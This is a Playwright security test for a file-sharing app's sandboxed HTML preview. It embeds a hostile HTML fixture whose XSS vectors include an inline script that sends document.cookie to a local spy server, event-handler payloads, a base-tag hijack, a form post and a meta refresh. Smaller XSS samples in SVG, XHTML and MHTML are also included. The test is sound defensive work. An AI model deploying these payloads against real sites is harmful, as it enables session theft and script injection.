import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import zlib from 'node:zlib';
import { test, expect } from '@playwright/test';
import AxeBuilder from '@axe-core/playwright';
import { startMockOAuthServer } from '../mock-oauth-server.mjs';
import {
  PROOFS_DIR,
  PROOFS_SCREENSHOTS_DIR,
  ensureProofDirs,
  startDistribukInstance,
  signInWithGoogle,
  dismissConsentBannerIfVisible,
  attachErrorMonitors,
  inspectDiskEncryption,
} from '../helpers/harness.mjs';

// ---------------------------------------------------------------------------
// Deterministic Pure-Node PNG & HTML Fixtures
// ---------------------------------------------------------------------------

function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i += 1) {
    c ^= buf[i];
    for (let k = 0; k < 8; k += 1) {
      c = (c >>> 1) ^ (0xedb88320 & -(c & 1));
    }
  }
  return (c ^ 0xffffffff) >>> 0;
}

function pngChunk(type, data) {
  const typeBuf = Buffer.from(type, 'ascii');
  const lenBuf = Buffer.alloc(4);
  lenBuf.writeUInt32BE(data.length, 0);
  const crcBuf = Buffer.alloc(4);
  crcBuf.writeUInt32BE(crc32(Buffer.concat([typeBuf, data])), 0);
  return Buffer.concat([lenBuf, typeBuf, data, crcBuf]);
}

function buildCompactBadgePng(width = 72, height = 72) {
  const raw = Buffer.alloc((width * 4 + 1) * height);
  const cx = width / 2;
  const cy = height / 2;
  for (let y = 0; y < height; y += 1) {
    const rowStart = y * (width * 4 + 1);
    raw[rowStart] = 0;
    for (let x = 0; x < width; x += 1) {
      const idx = rowStart + 1 + x * 4;
      const dist = Math.hypot(x - cx, y - cy);
      if (dist <= 32 && dist >= 25) {
        // Royal blue ring (#1D4ED8)
        raw[idx] = 29;
        raw[idx + 1] = 78;
        raw[idx + 2] = 216;
        raw[idx + 3] = 255;
      } else if (dist < 14) {
        // Emerald center (#047857)
        raw[idx] = 4;
        raw[idx + 1] = 120;
        raw[idx + 2] = 87;
        raw[idx + 3] = 255;
      } else if (dist < 25) {
        // Soft indigo interior (#EEF2FF)
        raw[idx] = 238;
        raw[idx + 1] = 242;
        raw[idx + 2] = 255;
        raw[idx + 3] = 255;
      } else {
        raw[idx] = 0;
        raw[idx + 1] = 0;
        raw[idx + 2] = 0;
        raw[idx + 3] = 0;
      }
    }
  }
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8;
  ihdr[9] = 6;
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    pngChunk('IHDR', ihdr),
    pngChunk('IDAT', zlib.deflateSync(raw)),
    pngChunk('IEND', Buffer.alloc(0)),
  ]);
}

function sha256Hex(buf) {
  return crypto.createHash('sha256').update(buf).digest('hex');
}

const INLINE_BADGE_DATA_URI = `data:image/png;base64,${buildCompactBadgePng(72, 72).toString('base64')}`;

/**
 * Hostile HTML payload testing 9 distinct attack vectors against a live local HTTP spy server
 * AND Distribuk's own origin, while also embedding safe content (heading, inline CSS, data:image/png)
 * to verify legitimate visual rendering succeeds inside the strict sandbox.
 */
function buildHostileAttackHtml(spyBaseUrl, distribukBaseUrl) {
  return Buffer.from(
    `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Hostile Security Probe</title>
  <base href="${spyBaseUrl}/">
  <meta http-equiv="refresh" content="0;url=${spyBaseUrl}/meta-refresh">
  <link rel="preconnect" href="${spyBaseUrl}">
  <link rel="dns-prefetch" href="${spyBaseUrl}">
  <link title="quoted > close" rel="preconnect" href="${spyBaseUrl}">
  <link<link> rel="preconnect" href="${spyBaseUrl}">
  <noscript><link rel="preconnect" href="${spyBaseUrl}"></noscript>
  <link rel="stylesheet" href="${spyBaseUrl}/evil.css">
  <style>
    body {
      font-family: system-ui, -apple-system, sans-serif;
      color: #0F172A;
      background-color: #FFFFFF;
      background-image: url(${spyBaseUrl}/css-bg-exfil.png);
      margin: 24px;
    }
    h1 { color: #1D4ED8; font-size: 1.5rem; margin-bottom: 12px; }
    .safe-card { border: 1px solid #CBD5E1; border-radius: 10px; padding: 16px; background: #F8FAFC; }
  </style>
</head>
<body>
  <div class="safe-card">
    <h1 id="rendered-heading">Sandboxed Security Report</h1>
    <p id="rendered-body">Safe inline styles and embedded data-URI graphics render cleanly while active content stays sealed.</p>
    <img id="safe-data-img" src="${INLINE_BADGE_DATA_URI}" alt="Embedded verification badge" width="48" height="48">
  </div>

  <!-- Vector 1: Inline script attempting parent DOM taint, cookie/storage exfil & spy ping -->
  <script>
    window.__iframeScriptRan = true;
    try { window.top.__xss = 'inline-script'; } catch (e) {}
    try { window.parent.__xss = 'inline-script-parent'; } catch (e) {}
    try { localStorage.setItem('pwn', '1'); } catch (e) {}
    fetch('${spyBaseUrl}/inline-script-fetch?c=' + encodeURIComponent(document.cookie || 'none'));
  </script>

  <!-- Vector 2: External script load -->
  <script src="${spyBaseUrl}/external.js"></script>

  <!-- Vector 3: Inline event handler XSS -->
  <img src="data:image/gif;base64,R0lGODlhAQABAAD/ACwAAAAAAQABAAACADs=" onload="window.top.__xss='onload'; fetch('${spyBaseUrl}/img-onload')">
  <img src="${spyBaseUrl}/tracking-pixel.png" onerror="window.top.__xss='onerror'; fetch('${spyBaseUrl}/img-onerror')">

  <!-- Vector 4: Relative path hijack via <base> + direct Distribuk API exfil -->
  <img src="base-relative-pixel.png">
  <img src="${distribukBaseUrl}/api/me">

  <!-- Vector 5: Top-navigation phishing link -->
  <a id="top-nav-probe" href="${spyBaseUrl}/top-nav-escape" target="_top">Escape Top</a>

  <!-- Vector 6: Nested iframe smuggling -->
  <iframe src="${spyBaseUrl}/nested-iframe"></iframe>

  <!-- Vector 7: Form submission target -->
  <form id="evil-form" action="${spyBaseUrl}/form-post" method="POST">
    <input type="hidden" name="leak" value="1">
    <button id="evil-form-submit" type="submit">Submit</button>
  </form>
</body>
</html>
`,
    'utf8',
  );
}

/**
 * Clean, studio-grade HTML fixture (zero scripts, zero external URLs) for visual proofs 49-52
 * and strict zero-console-error WCAG 2.2 AA/AAA auditing.
 */
const CLEAN_REPORT_HTML_BUF = Buffer.from(
  `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Q4 Post-Quantum Vault Readiness Brief</title>
  <style>
    * { box-sizing: border-box; }
    body {
      margin: 0;
      padding: 28px;
      font-family: ui-sans-serif, system-ui, -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif;
      color: #0F172A;
      background: #FFFFFF;
      line-height: 1.55;
    }
    .header {
      display: flex;
      align-items: center;
      gap: 16px;
      padding-bottom: 18px;
      border-bottom: 1px solid #E2E8F0;
      margin-bottom: 20px;
    }
    .eyebrow {
      font-size: 12px;
      font-weight: 700;
      letter-spacing: 0.06em;
      text-transform: uppercase;
      color: #1D4ED8;
      margin: 0 0 4px 0;
    }
    h1 {
      margin: 0;
      font-size: 22px;
      line-height: 1.25;
      color: #0F172A;
    }
    .lead {
      color: #334155;
      margin: 0 0 20px 0;
      font-size: 14px;
    }
    .kpi-grid {
      display: grid;
      grid-template-columns: repeat(3, minmax(0, 1fr));
      gap: 12px;
      margin-bottom: 20px;
    }
    .kpi {
      border: 1px solid #E2E8F0;
      border-radius: 10px;
      padding: 14px;
      background: #F8FAFC;
    }
    .kpi-label {
      font-size: 11px;
      font-weight: 700;
      text-transform: uppercase;
      letter-spacing: 0.04em;
      color: #475569;
    }
    .kpi-val {
      margin-top: 6px;
      font-size: 18px;
      font-weight: 700;
      color: #0F172A;
    }
    table {
      width: 100%;
      border-collapse: collapse;
      font-size: 13px;
    }
    th, td {
      text-align: left;
      padding: 10px 12px;
      border-bottom: 1px solid #E2E8F0;
    }
    th {
      color: #475569;
      font-weight: 600;
      background: #F8FAFC;
    }
    .pill {
      display: inline-block;
      padding: 2px 8px;
      border-radius: 999px;
      font-size: 11px;
      font-weight: 700;
      background: #ECFDF5;
      color: #047857;
      border: 1px solid #A7F3D0;
    }
    @media (max-width: 520px) {
      body { padding: 16px; }
      .kpi-grid { grid-template-columns: 1fr; }
    }
  </style>
</head>
<body>
  <div class="header">
    <img src="${INLINE_BADGE_DATA_URI}" alt="Post-Quantum Verification Seal" width="52" height="52">
    <div>
      <p class="eyebrow">Distribuk · Verified Cryptographic Briefing</p>
      <h1>Q4 Post-Quantum Vault Readiness Report</h1>
    </div>
  </div>
  <p class="lead">
    All vault assets, metadata records, and tamper-evident audit proofs passed FIPS 203 ML-KEM-1024 and FIPS 204 ML-DSA-65 verification with zero plaintext leakage on disk.
  </p>
  <div class="kpi-grid">
    <div class="kpi">
      <div class="kpi-label">Key Encapsulation</div>
      <div class="kpi-val">ML-KEM-1024</div>
    </div>
    <div class="kpi">
      <div class="kpi-label">Audit Signatures</div>
      <div class="kpi-val">ML-DSA-65</div>
    </div>
    <div class="kpi">
      <div class="kpi-label">Verus Proofs</div>
      <div class="kpi-val">6 Modules · 0 Errors</div>
    </div>
  </div>
  <table>
    <thead>
      <tr>
        <th>Control Plane</th>
        <th>Mechanism</th>
        <th>Status</th>
      </tr>
    </thead>
    <tbody>
      <tr>
        <td>HTML Preview Isolation</td>
        <td>Opaque sandbox="" + srcdoc + zero-network CSP</td>
        <td><span class="pill">Verified</span></td>
      </tr>
      <tr>
        <td>Active Polyglot Guard</td>
        <td>XHTML / SVG / JS / MHTML fail-closed</td>
        <td><span class="pill">Verified</span></td>
      </tr>
      <tr>
        <td>Accessible Source Audit</td>
        <td>100% textContent View Source + WCAG AAA</td>
        <td><span class="pill">Verified</span></td>
      </tr>
    </tbody>
  </table>
</body>
</html>
`,
  'utf8',
);

const BLOCKED_XHTML_BUF = Buffer.from(
  '<?xml version="1.0" encoding="UTF-8"?><html xmlns="http://www.w3.org/1999/xhtml"><body><script>window.__xss=1</script></body></html>',
  'utf8',
);
const BLOCKED_SVG_BUF = Buffer.from(
  '<svg xmlns="http://www.w3.org/2000/svg" onload="window.__xss=1"><script>window.__xss=1</script></svg>',
  'utf8',
);
const BLOCKED_JS_BUF = Buffer.from('window.__xss = 1;\n', 'utf8');
const BLOCKED_MHTML_BUF = Buffer.from(
  'From: <test@example.com>\r\nSubject: Probe\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n<script>window.__xss=1</script>\r\n',
  'utf8',
);

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

async function startSpyHttpServer() {
  const hits = [];
  let tcpConnections = 0;
  const server = http.createServer((req, res) => {
    hits.push({
      method: req.method,
      url: req.url,
      referer: req.headers.referer || null,
      origin: req.headers.origin || null,
    });
    res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
    res.end('spy-ok');
  });
  server.on('connection', () => {
    tcpConnections += 1;
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address();
  const baseUrl = `http://127.0.0.1:${addr.port}`;
  return {
    baseUrl,
    hits,
    getTcpConnections: () => tcpConnections,
    reset: () => {
      hits.length = 0;
      tcpConnections = 0;
    },
    close: () => new Promise((resolve) => server.close(resolve)),
  };
}

async function waitForNextFrames(page) {
  await page.evaluate(
    () => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))),
  );
}

async function dismissAllToasts(page) {
  const closeBtns = page.locator('#toast-region .toast-close');
  while ((await closeBtns.count()) > 0) {
    try {
      await closeBtns.first().click({ timeout: 1000 });
    } catch {
      break;
    }
    await waitForNextFrames(page);
  }
  await expect(page.locator('#toast-region .toast')).toHaveCount(0);
}

async function installBlobAndXssProbes(context) {
  await context.addInitScript(() => {
    const created = [];
    const revoked = [];
    const active = new Set();
    const origCreate = URL.createObjectURL.bind(URL);
    const origRevoke = URL.revokeObjectURL.bind(URL);

    URL.createObjectURL = function patchedCreateObjectURL(obj) {
      const url = origCreate(obj);
      created.push({ url, type: obj?.type || null });
      active.add(url);
      return url;
    };
    URL.revokeObjectURL = function patchedRevokeObjectURL(url) {
      revoked.push(url);
      active.delete(url);
      return origRevoke(url);
    };

    window.__blobUrlTracker = {
      snapshot: () => ({
        createdCount: created.length,
        createdHtmlBlobCount: created.filter((c) => String(c.type || '').includes('html')).length,
        revokedCount: revoked.length,
        activeCount: active.size,
        active: Array.from(active),
      }),
    };
  });
}

function isExpectedSandboxBlockConsoleMessage(msg) {
  return /Blocked script execution|Content Security Policy|Refused to (load|execute|frame|apply|connect)|sandboxed|allow-scripts|allow-forms|allow-top-navigation|frame-src|default-src/i.test(
    String(msg || ''),
  );
}

async function measureSandboxedHtmlUx(page, label, { hasSandboxedIframe = false } = {}) {
  await page.waitForTimeout(220);
  await waitForNextFrames(page);

  let builder = new AxeBuilder({ page }).withTags(['wcag2a', 'wcag2aa', 'wcag21aa', 'wcag22aa']);
  if (hasSandboxedIframe) {
    // Prevent @axe-core/playwright v4.10.2 from attempting script injection into the
    // opaque-origin `sandbox=""` iframe (legacyMode + iframes:false scans mainFrame only,
    // still auditing <iframe title/aria-describedby> host + all modal chrome cleanly).
    builder = builder.setLegacyMode(true).options({ iframes: false });
  }
  const axe = await builder.analyze();

  const metrics = await page.evaluate(() => {
    const docEl = document.documentElement;
    const vw = window.innerWidth;
    const vh = window.innerHeight;
    const overflow = {
      scrollWidth: docEl.scrollWidth,
      clientWidth: docEl.clientWidth,
      hasHorizontalOverflow: docEl.scrollWidth > docEl.clientWidth + 1,
    };

    const bodyPx = parseFloat(getComputedStyle(document.body).fontSize) || 0;
    const h1s = Array.from(document.querySelectorAll('h1')).filter((n) => n.offsetParent !== null);
    const h2s = Array.from(document.querySelectorAll('h2')).filter((n) => n.offsetParent !== null);
    const maxH1Px = h1s.reduce((m, n) => Math.max(m, parseFloat(getComputedStyle(n).fontSize) || 0), 0);
    const maxH2Px = h2s.reduce((m, n) => Math.max(m, parseFloat(getComputedStyle(n).fontSize) || 0), 0);
    const typography = {
      bodyPx,
      h1Count: h1s.length,
      maxH1Px,
      maxH2Px,
      bodyAtLeast14: bodyPx >= 14,
      hierarchyValid: h1s.length === 1 && bodyPx >= 14 && maxH1Px > maxH2Px && maxH2Px > bodyPx,
    };

    const modal = document.querySelector('#modal-root .modal-dialog');
    const modalIssues = [];
    if (modal && modal.offsetParent !== null) {
      const mRect = modal.getBoundingClientRect();
      if (mRect.top < -1 || mRect.left < -1 || mRect.right > vw + 1 || mRect.bottom > vh + 2) {
        modalIssues.push({
          issue: 'modal_exceeds_viewport',
          rect: { left: Math.round(mRect.left), right: Math.round(mRect.right), bottom: Math.round(mRect.bottom) },
          viewport: { vw, vh },
        });
      }
      const controls = Array.from(modal.querySelectorAll('button, a[href], select, input'));
      for (const b of controls) {
        if (b.offsetParent === null) continue;
        const r = b.getBoundingClientRect();
        if (r.width === 0 || r.height === 0) continue;
        if (r.right > mRect.right + 2 || r.left < mRect.left - 2) {
          modalIssues.push({
            issue: 'control_clipped_in_modal',
            text: (b.innerText || b.getAttribute('aria-label') || b.id || b.tagName).trim().slice(0, 40),
          });
        }
      }
    }

    const scopeRoot = modal && modal.offsetParent !== null ? modal : document;
    const interactive = Array.from(
      scopeRoot.querySelectorAll('button, a[href], input:not([type="hidden"]), select, textarea'),
    ).filter((el) => {
      if (el.offsetParent === null) return false;
      const r = el.getBoundingClientRect();
      return r.width > 0 && r.height > 0;
    });
    const smallTargets = [];
    for (const el of interactive) {
      const r = el.getBoundingClientRect();
      if (r.width < 43.5 || r.height < 43.5) {
        smallTargets.push({
          tag: el.tagName.toLowerCase(),
          id: el.id || null,
          text: (el.innerText || el.getAttribute('aria-label') || '').trim().slice(0, 40),
          width: Math.round(r.width * 10) / 10,
          height: Math.round(r.height * 10) / 10,
        });
      }
    }

    const topbarCollisions = [];
    const topbar = document.querySelector('.topbar-inner');
    if (topbar) {
      const kids = Array.from(topbar.children).filter((n) => n.offsetParent !== null);
      for (let i = 0; i < kids.length; i += 1) {
        for (let j = i + 1; j < kids.length; j += 1) {
          const a = kids[i].getBoundingClientRect();
          const b = kids[j].getBoundingClientRect();
          const overlapX = Math.min(a.right, b.right) - Math.max(a.left, b.left);
          const overlapY = Math.min(a.bottom, b.bottom) - Math.max(a.top, b.top);
          if (overlapX > 2 && overlapY > 2) {
            topbarCollisions.push({ i, j, overlapX: Math.round(overlapX), overlapY: Math.round(overlapY) });
          }
        }
      }
    }

    const missingI18nKeys = Array.from(window.__distribukMissingI18nKeys || []);
    return {
      overflow,
      typography,
      modalIssues,
      checkedTargets: interactive.length,
      smallTargets,
      topbarCollisions,
      missingI18nKeys,
    };
  });

  return {
    label,
    viewport: page.viewportSize(),
    axeViolations: axe.violations.map((v) => ({
      id: v.id,
      impact: v.impact,
      nodes: v.nodes.length,
      targets: v.nodes.slice(0, 3).map((n) => n.target),
    })),
    ...metrics,
  };
}

// ---------------------------------------------------------------------------
// Test Suite
// ---------------------------------------------------------------------------

test.describe.serial('Sandboxed HTML Preview + View Source (Live HTTP Spy Server, Security Isolation & Visual Proofs)', () => {
  let oauth = null;
  let instance = null;
  let spy = null;

  const securityProof = {
    cspUnchangedVerified: false,
    spyServerPositiveControlVerified: false,
    hostileVectorsTested: [
      'inline_script_top_parent_xss_and_fetch',
      'external_script_src',
      'img_onload_and_onerror_handlers',
      'external_img_tracking_pixel',
      'external_stylesheet_and_css_background_url',
      'meta_http_equiv_refresh_redirect',
      'base_tag_hijack_and_same_origin_api_probe',
      'top_navigation_link_form_post_and_nested_iframe',
      'link_preconnect_and_dns_prefetch_tcp_side_channel',
    ],
    spyServerHitsDuringHostileRender: -1,
    spyTcpConnectionsDuringHostileRender: -1,
    expectedChromiumSandboxCspBlocks: 0,
    unexpectedConsoleErrors: [],
    sandboxAttrEmptyVerified: false,
    opaqueOriginContentDocumentNullVerified: false,
    zeroHtmlBlobUrlsMinted: false,
    safeHeadingAndDataUriPngRendered: false,
    viewSourceTextContentAndFocusPreserved: false,
    activeMimesStillBlocked: [],
    burnAfterReadHtmlGuardrailVerified: false,
    zeroExtraNetworkDownloadVerified: false,
    xssCanaryUntouched: false,
    auditChainAndDiskEncryptionVerified: false,
  };

  test.beforeAll(async () => {
    ensureProofDirs();
    spy = await startSpyHttpServer();
    oauth = await startMockOAuthServer();
    instance = await startDistribukInstance({
      name: 'sandboxed-html-preview',
      oauth,
      adminEmails: ['alice@acme.test'],
    });
  });

  test.afterAll(async () => {
    if (instance) await instance.stop({ removeDataDir: true });
    if (oauth) await oauth.close();
    if (spy) await spy.close();
  });

  test('1. Proves all 9 hostile HTML vectors are sealed (0 HTTP hits & 0 TCP preconnects), zero HTML Blob URLs, View Source focus/escape & Burn-After-Read non-bypass', async ({
    browser,
  }) => {
    // Positive control: prove our local HTTP spy server is live and records HTTP hits & TCP connections
    const probeResp = await fetch(`${spy.baseUrl}/positive-control`, {
      headers: { Connection: 'close' },
    });
    expect(probeResp.status).toBe(200);
    expect(spy.hits.length).toBe(1);
    expect(spy.getTcpConnections()).toBeGreaterThanOrEqual(1);
    spy.reset();
    securityProof.spyServerPositiveControlVerified = true;

    const hostileHtmlBuf = buildHostileAttackHtml(spy.baseUrl, instance.baseUrl);
    const hostileHtmlSha = sha256Hex(hostileHtmlBuf);

    const ownerCtx = await browser.newContext({
      viewport: { width: 1440, height: 900 },
      permissions: ['clipboard-read', 'clipboard-write'],
      acceptDownloads: true,
    });
    await installBlobAndXssProbes(ownerCtx);
    const page = await ownerCtx.newPage();
    const errors = attachErrorMonitors(page);

    const downloadReqCounts = new Map();
    const spyResponses = [];
    const spyFailedRequests = [];
    page.on('response', (res) => {
      if (res.url().startsWith(spy.baseUrl)) {
        spyResponses.push({ url: res.url(), status: res.status() });
      }
    });
    page.on('requestfailed', (req) => {
      if (req.url().startsWith(spy.baseUrl)) {
        spyFailedRequests.push({ url: req.url(), error: req.failure()?.errorText || '' });
      }
    });
    page.on('request', (req) => {
      const url = req.url();
      const m = url.match(/\/api\/assets\/([^/]+)\/download/);
      if (m) {
        downloadReqCounts.set(m[1], (downloadReqCounts.get(m[1]) || 0) + 1);
      }
    });

    try {
      await page.goto(instance.baseUrl, { waitUntil: 'networkidle' });
      await signInWithGoogle(page, 'alice@acme.test', { paceMs: 120 });
      await dismissConsentBannerIfVisible(page);

      // 1. Verify parent CSP is 100% unchanged (frame-src blob:, no 'self', no unsafe-inline scripts)
      const rootResp = await page.request.get(`${instance.baseUrl}/`);
      const csp = rootResp.headers()['content-security-policy'] || '';
      expect(csp).toContain("script-src 'self'");
      expect(csp).not.toContain("script-src 'self' 'unsafe-inline'");
      expect(csp).toContain('frame-src blob:;');
      expect(csp).not.toContain("frame-src 'self'");
      expect(csp).toContain("object-src 'none'");
      expect(csp).toContain("frame-ancestors 'none'");
      securityProof.cspUnchangedVerified = true;

      // 2. Upload hostile HTML + still-blocked active web content (XHTML, SVG, JS, MHTML)
      const fileInput = page.locator('input[type="file"]');
      await fileInput.setInputFiles([
        { name: 'hostile-attack-report.html', mimeType: 'text/html', buffer: hostileHtmlBuf },
        { name: 'blocked-active.xhtml', mimeType: 'application/xhtml+xml', buffer: BLOCKED_XHTML_BUF },
        { name: 'blocked-active.svg', mimeType: 'image/svg+xml', buffer: BLOCKED_SVG_BUF },
        { name: 'blocked-active.js', mimeType: 'text/javascript', buffer: BLOCKED_JS_BUF },
        { name: 'blocked-mhtml.mht', mimeType: 'message/rfc822', buffer: BLOCKED_MHTML_BUF },
      ]);
      await expect(page.locator('#assets-table-host tbody tr')).toHaveCount(5);
      await dismissAllToasts(page);

      const assetsRes = await page.request.get(`${instance.baseUrl}/api/assets`);
      const { assets } = await assetsRes.json();
      const byName = new Map(assets.map((a) => [a.filename, a]));
      const hostileAsset = byName.get('hostile-attack-report.html');
      expect(hostileAsset.preview).toEqual({
        supported: true,
        kind: 'sandboxed_html',
        max_bytes: 2 * 1024 * 1024,
      });

      // Verify still-blocked active MIME types have 0 preview triggers and preview_verified: 0
      for (const blocked of [
        { name: 'blocked-active.xhtml', mime: 'application/xhtml+xml' },
        { name: 'blocked-active.svg', mime: 'image/svg+xml' },
        { name: 'blocked-active.js', mime: 'text/javascript' },
        { name: 'blocked-mhtml.mht', mime: 'message/rfc822' },
      ]) {
        const asset = byName.get(blocked.name);
        expect(asset.preview.supported).toBe(false);
        expect(asset.preview.kind).toBe('none');
        expect(asset.preview.reason).toBe('active_content_blocked');
        const row = page.locator('#assets-table-host tbody tr', { hasText: blocked.name });
        await expect(row.locator('.preview-trigger-btn')).toHaveCount(0);
        const dlResp = await page.request.get(`${instance.baseUrl}/api/assets/${asset.id}/download`);
        expect(dlResp.status()).toBe(200);
        expect(dlResp.headers()['x-distribuk-preview-verified']).toBe('0');
        expect(dlResp.headers()['content-disposition']).toMatch(/^attachment;/);
        securityProof.activeMimesStillBlocked.push(blocked.mime);
      }

      // Verify raw HTML download preserves attachment + nosniff + no-store + Preview-Verified: 1
      const rawHtmlResp = await page.request.get(`${instance.baseUrl}/api/assets/${hostileAsset.id}/download`);
      expect(rawHtmlResp.status()).toBe(200);
      expect(rawHtmlResp.headers()['content-disposition']).toMatch(/^attachment;/);
      expect(rawHtmlResp.headers()['x-content-type-options']).toBe('nosniff');
      expect(rawHtmlResp.headers()['cache-control']).toBe('no-store');
      expect(rawHtmlResp.headers()['x-distribuk-preview-verified']).toBe('1');

      // Reset download count tracker before UI preview click
      downloadReqCounts.clear();
      const parentUrlBefore = page.url();

      // 3. Open Sandboxed HTML Preview on hostile-attack-report.html
      const triggerId = `dash-preview-btn-${hostileAsset.id}`;
      await page.evaluate((id) => {
        window.__htmlPreviewTrigger = document.getElementById(id);
      }, triggerId);
      await page.locator(`#${triggerId}`).click();

      const dialog = page.locator('#modal-root [role="dialog"][aria-modal="true"]');
      await expect(dialog).toBeVisible();
      await expect(dialog.locator('.preview-sandbox-badge')).toBeVisible();
      await expect(dialog.locator('#preview-html-sandbox-notice')).toBeVisible();
      await expect(dialog.locator('#preview-html-rendered-btn')).toHaveAttribute('aria-pressed', 'true');
      await expect(dialog.locator('#preview-html-source-btn')).toHaveAttribute('aria-pressed', 'false');

      const iframe = dialog.locator('iframe.preview-html-frame');
      await expect(iframe).toBeVisible();

      // Verify strict sandbox="" attribute, zero src attribute, srcdoc preamble, and opaque origin
      const frameProps = await iframe.evaluate((el) => ({
        hasSandboxAttr: el.hasAttribute('sandbox'),
        sandboxValue: el.getAttribute('sandbox'),
        hasSrcAttr: el.hasAttribute('src'),
        hasSrcdocAttr: el.hasAttribute('srcdoc'),
        srcdocStartsWithPreamble: String(el.getAttribute('srcdoc') || '').startsWith(
          '<!DOCTYPE html><html><head><meta charset="utf-8">',
        ),
        srcdocHasCspMeta: String(el.getAttribute('srcdoc') || '').includes(
          "http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; script-src 'none';",
        ),
        referrerPolicy: el.getAttribute('referrerpolicy'),
        allow: el.getAttribute('allow'),
        contentDocumentIsNull: el.contentDocument === null,
      }));
      expect(frameProps).toEqual({
        hasSandboxAttr: true,
        sandboxValue: '',
        hasSrcAttr: false,
        hasSrcdocAttr: true,
        srcdocStartsWithPreamble: true,
        srcdocHasCspMeta: true,
        referrerPolicy: 'no-referrer',
        allow:
          "camera 'none'; microphone 'none'; geolocation 'none'; payment 'none'; autoplay 'none'; fullscreen 'none'",
        contentDocumentIsNull: true,
      });
      securityProof.sandboxAttrEmptyVerified = true;
      securityProof.opaqueOriginContentDocumentNullVerified = true;

      // Verify safe HTML content & data:image/png actually rendered inside the sandboxed frame
      const frameLoc = page.frameLocator('iframe.preview-html-frame');
      await expect(frameLoc.locator('#rendered-heading')).toHaveText('Sandboxed Security Report');
      await expect(frameLoc.locator('#safe-data-img')).toBeVisible();
      // Note: frameLocator.evaluate runs in Chromium utility world; verify data-URI image decoded
      const imgRect = await frameLoc.locator('#safe-data-img').boundingBox();
      expect(imgRect && imgRect.width >= 40 && imgRect.height >= 40).toBe(true);
      securityProof.safeHeadingAndDataUriPngRendered = true;

      // Click the top-navigation escape link & form submit inside the sandboxed iframe -> MUST be blocked
      await frameLoc.locator('#top-nav-probe').click({ force: true });
      await frameLoc.locator('#evil-form-submit').click({ force: true });
      // Wait 550ms to catch any async meta-refresh / fetch / network exfil attempts
      await page.waitForTimeout(550);

      expect(page.url()).toBe(parentUrlBefore);
      expect(await page.evaluate(() => window.__xss)).toBeUndefined();
      expect(spy.hits).toEqual([]);
      expect(spy.getTcpConnections()).toBe(0);
      expect(spyResponses).toEqual([]);
      for (const failed of spyFailedRequests) {
        expect(failed.error).toMatch(/^(csp|net::ERR_BLOCKED_BY_CSP|net::ERR_ABORTED)$/i);
      }
      securityProof.spyServerHitsDuringHostileRender = spy.hits.length;
      securityProof.spyTcpConnectionsDuringHostileRender = spy.getTcpConnections();

      // Verify ZERO text/html Blob URLs were created on Distribuk's origin!
      const blobSnapDuringRender = await page.evaluate(() => window.__blobUrlTracker.snapshot());
      expect(blobSnapDuringRender.createdCount).toBe(0);
      expect(blobSnapDuringRender.createdHtmlBlobCount).toBe(0);
      securityProof.zeroHtmlBlobUrlsMinted = true;

      // 4. Switch to View Source -> focus preserved, iframe unmounted, raw markup rendered via textContent
      const sourceBtn = dialog.locator('#preview-html-source-btn');
      const renderedBtn = dialog.locator('#preview-html-rendered-btn');
      await sourceBtn.click();
      await expect(sourceBtn).toHaveAttribute('aria-pressed', 'true');
      await expect(renderedBtn).toHaveAttribute('aria-pressed', 'false');
      expect(await page.evaluate(() => document.activeElement?.id)).toBe('preview-html-source-btn');
      await expect(dialog.locator('iframe.preview-html-frame')).toHaveCount(0);

      const preEl = dialog.locator('pre.preview-code-pre');
      await expect(preEl).toBeVisible();
      await expect(preEl).toContainText('<script>');
      await expect(preEl).toContainText('Sandboxed Security Report');
      expect(await dialog.locator('script').count()).toBe(0);

      // Wrap Lines & Copy Text in View Source mode
      await expect(dialog.locator('#preview-wrap-btn')).toHaveAttribute('aria-pressed', 'true');
      expect(await preEl.evaluate((n) => getComputedStyle(n).whiteSpace)).toBe('pre-wrap');
      await dialog.locator('#preview-wrap-btn').click();
      await expect(dialog.locator('#preview-wrap-btn')).toHaveAttribute('aria-pressed', 'false');
      expect(await preEl.evaluate((n) => getComputedStyle(n).whiteSpace)).toBe('pre');
      await dialog.locator('#preview-copy-text-btn').click();
      expect(await page.evaluate(() => navigator.clipboard.readText())).toContain('Sandboxed Security Report');

      // Switch back to Sandboxed View -> focus preserved, iframe re-mounted cleanly with sandbox=""
      await renderedBtn.click();
      await expect(renderedBtn).toHaveAttribute('aria-pressed', 'true');
      expect(await page.evaluate(() => document.activeElement?.id)).toBe('preview-html-rendered-btn');
      await expect(iframe).toBeVisible();
      expect(await iframe.getAttribute('sandbox')).toBe('');
      await expect(frameLoc.locator('#rendered-heading')).toHaveText('Sandboxed Security Report');
      securityProof.viewSourceTextContentAndFocusPreserved = true;

      // In-modal Download MUST save exact SHA-256 bytes with ZERO extra server requests
      expect(downloadReqCounts.get(hostileAsset.id)).toBe(1);
      const [dlEvent] = await Promise.all([
        page.waitForEvent('download'),
        dialog.locator('#preview-download-btn').click(),
      ]);
      expect(sha256Hex(fs.readFileSync(await dlEvent.path()))).toBe(hostileHtmlSha);
      expect(downloadReqCounts.get(hostileAsset.id)).toBe(1);
      securityProof.zeroExtraNetworkDownloadVerified = true;

      // Escape closes modal, returns focus to trigger, leaves 0 active blob URLs
      await page.keyboard.press('Escape');
      await expect(dialog).toHaveCount(0);
      expect(await page.evaluate(() => document.activeElement === window.__htmlPreviewTrigger)).toBe(true);
      await expect
        .poll(() => page.evaluate(() => window.__blobUrlTracker.snapshot().activeCount))
        .toBe(0);
      expect(
        await page.evaluate(() => window.__blobUrlTracker.snapshot().createdHtmlBlobCount),
      ).toBe(0);

